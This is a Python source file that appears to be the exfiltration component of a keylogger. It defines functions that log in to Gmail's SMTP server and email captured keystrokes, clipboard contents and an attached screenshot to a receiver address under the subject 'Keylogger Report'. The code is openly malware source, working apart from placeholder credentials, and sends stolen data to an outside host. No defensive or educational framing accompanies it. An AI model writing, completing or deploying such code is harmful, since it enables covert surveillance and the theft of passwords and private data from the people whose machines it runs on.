import smtplib, ssl
from email.mime.multipart import MIMEMultipart
from email.mime.text import MIMEText
from email.mime.base import MIMEBase
from email import encoders
import os

def sendEmail(message):
    smtp_server = "smtp.gmail.com"
    port = 587
    sender_email = "Sender Email"
    password = "which you will get from sender app passwords"
    receiver_email = "receiver email"

    server = None
    try:
        server = smtplib.SMTP(smtp_server, port)
        server.ehlo()
        server.starttls()
        server.ehlo()
        server.login(sender_email, password)
        server.sendmail(sender_email, receiver_email, message)
    except Exception as e:
        print(e)
    finally:
        if server is not None:
            server.quit()

def sendEmailWithAttachment(keystroke_message, clipboard_message, screenshot_path=None):
    smtp_server = "smtp.gmail.com"
    port = 587
    sender_email = "Sender Email"
    password = "which you will get from sender app passwords"
    receiver_email = "receiver email"

    msg = MIMEMultipart()
    msg['From'] = sender_email
    msg['To'] = receiver_email
    msg['Subject'] = "Keylogger Report - Keystrokes, Clipboard & Screenshot"
    
    # Create email body
    email_body = f"""
Keylogger Report:
================

KEYSTROKES CAPTURED:
{keystroke_message if keystroke_message else "No keystrokes captured"}

CLIPBOARD ACTIVITY:
{clipboard_message if clipboard_message else "No clipboard activity"}
    """
    
    msg.attach(MIMEText(email_body, 'plain'))

    # Attach screenshot if available
    if screenshot_path and os.path.exists(screenshot_path):
        with open(screenshot_path, "rb") as attachment:
            part = MIMEBase("application", "octet-stream")
            part.set_payload(attachment.read())
            encoders.encode_base64(part)
            part.add_header(
                "Content-Disposition",
                f"attachment; filename={os.path.basename(screenshot_path)}",
            )
            msg.attach(part)

    server = None
    try:
        server = smtplib.SMTP(smtp_server, port)
        server.ehlo()
        server.starttls()
        server.ehlo()
        server.login(sender_email, password)
        server.sendmail(sender_email, receiver_email, msg.as_string())
        print("Email sent successfully!")
    except Exception as e:
        print(f"Error sending email: {e}")
    finally:
        if server is not None:

            server.quit()

